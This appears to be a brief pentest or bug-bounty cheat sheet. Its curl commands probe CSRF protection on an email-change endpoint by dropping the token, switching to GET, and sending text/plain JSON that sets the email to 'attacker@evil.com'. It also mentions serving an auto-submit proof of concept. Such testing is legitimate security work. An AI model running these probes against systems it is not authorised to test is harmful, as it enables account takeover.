# csrf — Examples

Endpoint: POST /api/email/change (own account).

```bash
D=target.com
# baseline with token
TOKEN=$(curl -s -b 'session=you' "https://app.$D/account" | grep -oE 'csrf" value="[^"]+' | cut -d'"' -f3)
curl -s -o /dev/null -w 'with token: %{http_code}\n' -b 'session=you' -X POST "https://app.$D/api/email/change" \
  -d "email=you@test.com&csrf=$TOKEN"

# no token
curl -s -w '\nno token: %{http_code}\n' -b 'session=you' -X POST "https://app.$D/api/email/change" \
  -d "email=attacker@evil.com"

# GET with params
curl -s -o /dev/null -w 'GET variant: %{http_code}\n' -b 'session=you' \
  "https://app.$D/api/email/change?email=attacker@evil.com&csrf=$TOKEN"

# text/plain JSON (needs CORS or no-preflight)
curl -s -w '\ntext/plain: %{http_code}\n' -b 'session=you' -X POST "https://app.$D/api/email/change" \
  -H 'Content-Type: text/plain' -d '{"email":"attacker@evil.com"}'
```

Then serve a local auto-submit PoC and confirm the change lands. Log to `csrf-leads.json` + `notes/`.
